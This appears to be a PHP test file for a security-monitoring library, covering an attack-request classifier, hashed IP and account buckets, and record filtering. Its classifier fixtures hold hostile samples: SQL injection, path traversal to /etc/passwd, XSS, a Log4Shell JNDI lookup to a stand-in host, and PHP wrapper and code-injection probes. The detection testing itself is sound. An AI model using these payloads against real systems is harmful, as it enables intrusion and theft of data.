<?php

use Codeva\Watch\Support\AttackPatterns;
use Codeva\Watch\Support\SecurityBuckets;
use Codeva\Watch\Transport\RecordShaper;
use Codeva\Watch\Transport\SampleRate;

it('names the attack a request line looks like', function (string $uri, ?string $class) {
    expect(AttackPatterns::classify($uri))->toBe($class);
})->with([
    'union select' => ['/products?id=1%20UNION%20ALL%20SELECT%20password%20FROM%20users', 'sql_injection'],
    'or 1=1' => ["/login?user=admin'+or+'1'='1", 'sql_injection'],
    'traversal' => ['/download?file=../../../../etc/passwd', 'path_traversal'],
    'double encoded traversal' => ['/static/%252e%252e%252f%252e%252e%252fetc/hosts', 'path_traversal'],
    'etc passwd alone' => ['/index.php?page=/etc/passwd', 'path_traversal'],
    'script tag' => ['/search?q=%3Cscript%3Ealert(1)%3C/script%3E', 'xss'],
    'log4shell' => ['/?x=${jndi:ldap://evil.test/a}', 'jndi'],
    'php wrapper' => ['/index.php?page=php://filter/convert.base64-encode/resource=index', 'php_wrapper'],
    'base64_decode' => ['/?cmd=base64_decode(ZWNobyAx)', 'code_injection'],
    'ordinary page' => ['/blog/union-station-selection?page=2', null],
    'ordinary search' => ['/search?q=select+a+plan', null],
    'nothing' => ['', null],
]);

it('reads no further than the first few kilobytes', function () {
    expect(AttackPatterns::classify('/?q='.str_repeat('a', 5_000).'../../etc/passwd'))->toBeNull();
});

it('hashes the same account the same way however it was typed, and differently the next day', function () {
    $buckets = new SecurityBuckets('base64:'.base64_encode(str_repeat('k', 32)));
    $monday = (float) strtotime('2026-12-07 10:00:00 UTC');

    $bucket = $buckets->account('Anna@Example.com ', $monday);

    expect($bucket)->toMatch('/^[0-9a-f]{16}$/')
        ->and($buckets->account('anna@example.com', $monday + 3600))->toBe($bucket)
        ->and($buckets->account('anna@example.com', $monday + 86_400))->not->toBe($bucket)
        ->and($buckets->ip('203.0.113.9', $monday))->not->toBe($buckets->account('203.0.113.9', $monday));
});

it('depends on the app key, and gives no bucket without one', function () {
    $now = (float) strtotime('2026-12-07 10:00:00 UTC');

    expect((new SecurityBuckets('one'))->ip('203.0.113.9', $now))->not->toBe((new SecurityBuckets('two'))->ip('203.0.113.9', $now))
        ->and((new SecurityBuckets(''))->ip('203.0.113.9', $now))->toBe('')
        ->and((new SecurityBuckets('one'))->account('', $now))->toBe('');
});

it('sends a security record with only the allowed fields, never sampled', function () {
    $shaper = new RecordShaper('token', new SampleRate(0.1), environment: 'production');

    $record = $shaper->shape([
        't' => 'security', 'v' => 1, 'timestamp' => 1.5, 'event' => 'login_failed', 'guard' => 'web', 'route' => '/login',
        'ip_bucket' => 'aaaaaaaaaaaaaaaa', 'account_bucket' => 'bbbbbbbbbbbbbbbb', 'ip' => '203.0.113.9', 'user' => '42',
        'trace_id' => 'c0ffee00-0000-4000-8000-000000000000', 'email' => 'anna@example.com', 'url' => 'https://a.test/login?x=1',
    ]);

    expect($record)->toBe([
        'v' => 1, 't' => 'security', 'timestamp' => 1.5, 'event' => 'login_failed', 'guard' => 'web', 'route' => '/login',
        'ip_bucket' => 'aaaaaaaaaaaaaaaa', 'account_bucket' => 'bbbbbbbbbbbbbbbb', 'environment' => 'production', 'sample_rate' => 1.0,
    ]);
});
